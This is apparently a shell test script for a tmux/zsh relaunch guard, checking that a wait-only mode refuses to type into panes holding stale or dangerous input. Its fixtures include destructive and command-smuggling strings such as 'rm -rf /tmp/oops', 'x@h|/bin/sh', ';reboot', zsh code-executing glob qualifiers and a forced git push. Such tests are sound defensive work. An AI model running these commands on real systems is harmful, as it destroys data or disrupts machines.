      printf 'accepted\n' > "$TMP/zsh-$name.status"
    else
      a=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$win" -S -0)
      [ "$b" = "$a" ] && printf 'ok\n' > "$TMP/zsh-$name.status" || printf 'typed\n' > "$TMP/zsh-$name.status"
    fi
  ) &
  ZSH_REF_PIDS="$ZSH_REF_PIDS $!"
  ZSH_REF_NAMES="$ZSH_REF_NAMES $name"
}
ZSH_REF_PIDS=
ZSH_REF_NAMES=
start_zsh_waitonly_refusal_case 'gt'         180 '❯ '          'rm -rf /tmp/oops > '
start_zsh_waitonly_refusal_case 'ps2'        180 '$ '          'echo "unclosed' 'Enter' '50% '
start_zsh_waitonly_refusal_case 'yolo'        60 '$ '          '                                                   --yolo' 'C-a'
start_zsh_waitonly_refusal_case 'tilde'       60 '$ '          '                                               ~/bin/nuke' 'C-a'
start_zsh_waitonly_refusal_case 'amp'         60 '$ '          '                                               x@h&reboot' 'C-a'
start_zsh_waitonly_refusal_case 'pipe'        60 '$ '          '                                              x@h|/bin/sh' 'C-a'
start_zsh_waitonly_refusal_case 'glob'        60 '$ '          '                                             *(e:reboot:)' 'C-a'
start_zsh_waitonly_refusal_case 'bang'        60 '$ '          '                                                    x@h!!' 'C-a'
start_zsh_waitonly_refusal_case 'make'        60 '$ '          '                                              make deploy' 'C-a'
start_zsh_waitonly_refusal_case '2sp'         60 '$ '          '                                          stale  git:main' 'C-a'
start_zsh_waitonly_refusal_case 'gpf-pad'     60 '$ '          '                                          gpf origin:main' 'C-a'
start_zsh_waitonly_refusal_case 'stale-pad'   60 '$ '          '                                           stale git:main' 'C-a'
start_zsh_waitonly_refusal_case 'rp-v2'       60 '$ '          '                                                 v2 prod' 'C-a'
start_zsh_waitonly_refusal_case 'rp-word2'    60 '$ '          '                                                [1] prod' 'C-a'
start_zsh_waitonly_refusal_case 'pathcmd'     60 '$ '          '                                          /usr/bin/reboot' 'C-a'
start_zsh_waitonly_refusal_case 'dotscript'   60 '$ '          '                                               ./x.sh foo' 'C-a'
start_zsh_waitonly_refusal_case 'semi-rm'     60 '$ '          '                                 ; rm -rf /tmp/oops' 'C-a'
start_zsh_waitonly_refusal_case 'dot-glob'    60 '$ '          '                                             .(e:reboot:)' 'C-a'
start_zsh_waitonly_refusal_case 'tild-glob'   60 '$ '          '                                               ~(+reboot)' 'C-a'
start_zsh_waitonly_refusal_case 'git-eglob'   60 '$ '          '                                          git:(e.reboot.)' 'C-a'
start_zsh_waitonly_refusal_case 'lead-marg'   40 '$ '          ' git push --force origin main && rm x' 'C-a'
start_zsh_waitonly_refusal_case 'lead-wrap'   40 '$ '          ' git push --force origin main && rm -rf /tmp/oops' 'C-a'
start_zsh_waitonly_refusal_case 'robby-gpf'  180 '➜  ~ '       'gpf ❯ '
# shellcheck disable=SC2088 # Literal ~/ path typed as stale input into the pane.
start_zsh_waitonly_refusal_case 'robby-tild' 180 '➜  ~ '       '~/bin/nuke ❯ '
start_zsh_waitonly_refusal_case 'robby-rel'  180 '➜  ~ '       'bin/nuke ❯ '
start_zsh_waitonly_refusal_case 'robby-mid'  180 '➜  ~ '       'bin/nuke ✗ ❯ '
start_zsh_waitonly_refusal_case 'robby-sub'  180 '➜  ~ '       '(reboot) ❯ '
start_zsh_waitonly_refusal_case 'unsp-semi'  180 '➜  ~ '       'x@h;reboot ❯ '
start_zsh_waitonly_refusal_case 'unsp-amp'   180 '➜  ~ '       'x@h&reboot ❯ '
start_zsh_waitonly_refusal_case 'unsp-and'   180 '➜  ~ '       'x@h&&reboot ❯ '
start_zsh_waitonly_refusal_case 'unsp-pipe'  180 '➜  ~ '       'x@h|sh ❯ '
start_zsh_waitonly_refusal_case 'glob-qual'  180 '➜  ~ '       '.(e:reboot:) ❯ '
start_zsh_waitonly_refusal_case 'src-deploy' 180 'repo/src '   'deploy ❯ '
start_zsh_waitonly_refusal_case 'me-dep-pct' 180 'me@h '       'deploy % '
start_zsh_waitonly_refusal_case 'empty-cmd'  180 ''            'reboot $ '
start_zsh_waitonly_refusal_case 'empty-al'   180 ''            'deploy ❯ '
start_zsh_waitonly_refusal_case 'empty-dot'  180 ''            './nuke ✗ ❯ '
start_zsh_waitonly_refusal_case 'empty-rel'  180 ''            'bin/nuke ✗ ❯ '
start_zsh_waitonly_refusal_case 'empty-tu'   180 ''            '~me/bin/nuke ❯ '
# Executable relative-path script under pane cwd on empty and unrecognized prompts.
mkdir -p "$TMP/relcmd/bin" || fail 'could not create relcmd fixture'
printf '#!/bin/sh\necho nuke\n' > "$TMP/relcmd/bin/nuke"
chmod +x "$TMP/relcmd/bin/nuke"
for relcase in 'rel-empty::bin/nuke ❯ ' 'rel-meh:me@h :bin/nuke # '; do
  rname=${relcase%%:*}
  rrest=${relcase#*:}
  rprompt=${rrest%%:*}
  rkeys=${rrest#*:}
  "$REAL_TMUX" -L "$SOCKET" new-window -d -t repro: -n "zr-$rname" -c "$TMP/relcmd" || fail "zsh $rname window did not start"
  wait_settled "repro:zr-$rname" || fail "zsh $rname pane did not settle"
  "$REAL_TMUX" -L "$SOCKET" send-keys -t "repro:zr-$rname" -l "RPROMPT=''; PROMPT='${rprompt}'"
  "$REAL_TMUX" -L "$SOCKET" send-keys -t "repro:zr-$rname" Enter
  wait_settled "repro:zr-$rname" || fail "zsh $rname pane did not settle"
  "$REAL_TMUX" -L "$SOCKET" send-keys -t "repro:zr-$rname" -l "$rkeys"
  wait_settled "repro:zr-$rname" || fail "zsh $rname pane did not settle"
  (
    b=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "repro:zr-$rname" -S -0)
    if fm_backend_tmux_prepare_relaunch "repro:zr-$rname" wait-only > "$TMP/zsh-$rname-guard.out" 2>&1; then
      printf 'accepted\n' > "$TMP/zsh-$rname.status"
    else
      a=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "repro:zr-$rname" -S -0)
      [ "$b" = "$a" ] && printf 'ok\n' > "$TMP/zsh-$rname.status" || printf 'typed\n' > "$TMP/zsh-$rname.status"
    fi
  ) &
  ZSH_REF_PIDS="$ZSH_REF_PIDS $!"
  ZSH_REF_NAMES="$ZSH_REF_NAMES $rname"
done
# Stale text typed next to an actual active zsh RPROMPT (before cursor, at cursor, leading spaces).
for actcase in 'actrp:stale-input:' 'actat:stale:C-a' 'actsp:   stale:C-a'; do
  aname=${actcase%%:*}
  arest=${actcase#*:}
  akeys=${arest%%:*}
  aextra=${arest#*:}
  "$REAL_TMUX" -L "$SOCKET" new-window -d -t repro: -n "zr-$aname" || fail "zsh $aname window did not start"
  wait_settled "repro:zr-$aname" || fail "zsh $aname pane did not settle"
  "$REAL_TMUX" -L "$SOCKET" send-keys -t "repro:zr-$aname" -l "PROMPT='repo/proj ❯ '; RPROMPT='git:main'"
  "$REAL_TMUX" -L "$SOCKET" send-keys -t "repro:zr-$aname" Enter
  wait_settled "repro:zr-$aname" || fail "zsh $aname pane did not settle"
  "$REAL_TMUX" -L "$SOCKET" send-keys -t "repro:zr-$aname" -l "$akeys"
  [ -z "$aextra" ] || "$REAL_TMUX" -L "$SOCKET" send-keys -t "repro:zr-$aname" "$aextra"
  wait_settled "repro:zr-$aname" || fail "zsh $aname pane did not settle"
  (
    b=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "repro:zr-$aname" -S -0)
    if fm_backend_tmux_prepare_relaunch "repro:zr-$aname" wait-only > "$TMP/zsh-$aname-guard.out" 2>&1; then
      printf 'accepted\n' > "$TMP/zsh-$aname.status"
    else
      a=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "repro:zr-$aname" -S -0)
      [ "$b" = "$a" ] && printf 'ok\n' > "$TMP/zsh-$aname.status" || printf 'typed\n' > "$TMP/zsh-$aname.status"
    fi
  ) &
  ZSH_REF_PIDS="$ZSH_REF_PIDS $!"
  ZSH_REF_NAMES="$ZSH_REF_NAMES $aname"
done
# Hard-newline multi-line buffer below cursor_y (C-v C-j inserts literal newline in zsh zle).
"$REAL_TMUX" -L "$SOCKET" new-window -d -t repro: -n zr-below || fail 'zsh below window did not start'
wait_settled repro:zr-below || fail 'zsh below pane did not settle'
"$REAL_TMUX" -L "$SOCKET" send-keys -t repro:zr-below -l "RPROMPT=''; PROMPT='❯ '"
"$REAL_TMUX" -L "$SOCKET" send-keys -t repro:zr-below Enter
wait_settled repro:zr-below || fail 'zsh below pane did not settle'
"$REAL_TMUX" -L "$SOCKET" send-keys -t repro:zr-below C-v C-j
"$REAL_TMUX" -L "$SOCKET" send-keys -t repro:zr-below -l 'rm -rf /tmp/oops'
"$REAL_TMUX" -L "$SOCKET" send-keys -t repro:zr-below Up
wait_settled repro:zr-below || fail 'zsh below pane did not settle'
(
  b=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t repro:zr-below -S -0)
  if fm_backend_tmux_prepare_relaunch repro:zr-below wait-only > "$TMP/zsh-below-guard.out" 2>&1; then
    printf 'accepted\n' > "$TMP/zsh-below.status"
  else
    a=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t repro:zr-below -S -0)
    [ "$b" = "$a" ] && printf 'ok\n' > "$TMP/zsh-below.status" || printf 'typed\n' > "$TMP/zsh-below.status"
  fi
) &
ZSH_REF_PIDS="$ZSH_REF_PIDS $!"
ZSH_REF_NAMES="$ZSH_REF_NAMES below"
for pid in $ZSH_REF_PIDS; do
  wait "$pid" || fail 'real zsh refusal worker exited unexpectedly'
done
for zname in $ZSH_REF_NAMES; do
  [ "$(cat "$TMP/zsh-$zname.status" 2>/dev/null || true)" = ok ] || fail "wait-only failed on real zsh case $zname ($(cat "$TMP/zsh-$zname.status" 2>/dev/null || true))"
  grep -q 'error: tmux pane' "$TMP/zsh-$zname-guard.out" || fail "real zsh refusal case $zname lacked diagnostic"
done
printf 'ok - real zsh wait-only refuses > leftover, PS2, RPROMPT metacharacter/command payloads, below-cursor buffers, and aliases without typing\n'

mkdir -p "$TMP/zdot-slow" || fail 'could not create slow zdotdir'
mkfifo "$TMP/zsh-slowrc.fifo" || fail 'could not create zsh slowrc fifo'
exec 8<>"$TMP/zsh-slowrc.fifo"
cat > "$TMP/zdot-slow/.zshrc" <<SH
printf 'Loading zsh rc...\n'
IFS= read -r -t 2 < "$TMP/zsh-slowrc.fifo" || true
PROMPT='repo/proj λ '
RPROMPT='[ok]'
SH
"$REAL_TMUX" -L "$SOCKET" new-window -d -t repro: -n zshslowrc -e "ZDOTDIR=$TMP/zdot-slow" "$REAL_ZSH" -i || fail 'zsh slowrc window did not start'
TARGET=repro:zshslowrc
wait_for 'Loading zsh rc...' || fail 'zsh slowrc banner did not appear'
ZSH_SLOW_START=$SECONDS
fm_backend_tmux_prepare_relaunch "$TARGET" wait-only || fail 'wait-only returned early on slow .zshrc'
ZSH_SLOW_ELAPSED=$((SECONDS - ZSH_SLOW_START))
[ "$ZSH_SLOW_ELAPSED" -ge 1 ] || fail "wait-only returned too fast (${ZSH_SLOW_ELAPSED}s) before slow .zshrc finished"
ZSH_SLOW_CAP=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$TARGET" -S -0)
case "$ZSH_SLOW_CAP" in *'repo/proj λ'*) ;; *) fail 'wait-only returned before post-zshrc prompt rendered' ;; esac
exec 8>&-
printf 'ok - real zsh wait-only waits out deadline while .zshrc is still loading\n'

bash "$ROOT/tests/fm-control-relaunch.test.sh" test_tmux_guard_refusal_preserves_relaunch_record test_tmux_late_guard_refusal_restores_relaunch_record test_tmux_late_guard_signal_keeps_stop_marker \
  || fail 'guard refusal changed the relaunch record'
